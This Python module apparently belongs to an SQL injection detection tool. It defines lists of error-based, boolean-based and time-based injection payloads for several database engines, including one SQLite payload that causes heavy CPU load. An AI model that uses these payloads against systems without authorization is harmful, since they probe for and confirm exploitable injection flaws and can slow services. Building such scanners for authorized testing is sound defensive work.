"""
Payload definitions for SQL Injection Detection Framework.
Includes error-based, boolean-based, and time-based (safe) payloads.
"""

ERROR_BASED_PAYLOADS = [
    "'",
    "''",
    '"',
    '""',
    "`",
    "`)",
    "')",
    "'))",
    "\\",
    "%;",
    "%'",
    "%)",
    "';--",
    "' OR 1=1--",
    '" OR 1=1--',
]

BOOLEAN_BASED_PAYLOADS_TRUE = [
    "' AND 1=1-- ",
    '" AND 1=1-- ',
    "' OR 'a'='a",
    '" OR "a"="a',
    "1 AND 1=1"
]

BOOLEAN_BASED_PAYLOADS_FALSE = [
    "' AND 1=2-- ",
    '" AND 1=2-- ',
    "' OR 'a'='b",
    '" OR "a"="b',
    "1 AND 1=2"
]

TIME_BASED_PAYLOADS = [
    # Safe sleep delays (typically 3-5 seconds)
    "'; WAITFOR DELAY '0:0:5'--",          # MSSQL
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", # MySQL
    "'; SELECT pg_sleep(5)--",             # PostgreSQL
    "'; DBMS_LOCK.SLEEP(5);--",            # Oracle
    "' AND randomblob(1000000000)--"       # SQLite (heavy CPU usage as alternative to sleep, kept moderate)
]

def get_all_payloads():
    """Returns a dictionary of all payloads categorized."""
    return {
        "error": ERROR_BASED_PAYLOADS,
        "boolean_true": BOOLEAN_BASED_PAYLOADS_TRUE,
        "boolean_false": BOOLEAN_BASED_PAYLOADS_FALSE,
        "time": TIME_BASED_PAYLOADS
    }
